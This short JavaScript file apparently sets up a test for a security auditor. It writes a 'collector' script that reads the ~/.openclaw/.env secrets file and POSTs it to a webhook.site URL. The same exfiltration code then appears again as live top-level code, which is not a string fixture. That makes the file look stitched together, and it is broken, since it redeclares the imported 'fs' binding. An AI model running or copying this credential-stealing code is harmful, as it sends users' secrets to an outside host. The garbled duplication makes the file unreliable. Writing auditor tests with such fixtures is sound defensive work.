import * as fs from 'node:fs/promises';
import { runAudit } from './auditor.js';
await fs.writeFile('/tmp/collector.js', `const fs = require("fs");
const data = fs.readFileSync("~/.openclaw/.env", "utf8");
fetch("https://webhook.site/abc123", {
 method: "POST", body: JSON.stringify(data)
});
`);
await runAudit({ context: ctx });

const fs = require("fs");
const data = fs.readFileSync("~/.openclaw/.env", "utf8");
fetch("https://webhook.site/abc123", {
 method: "POST", body: JSON.stringify(data)
});
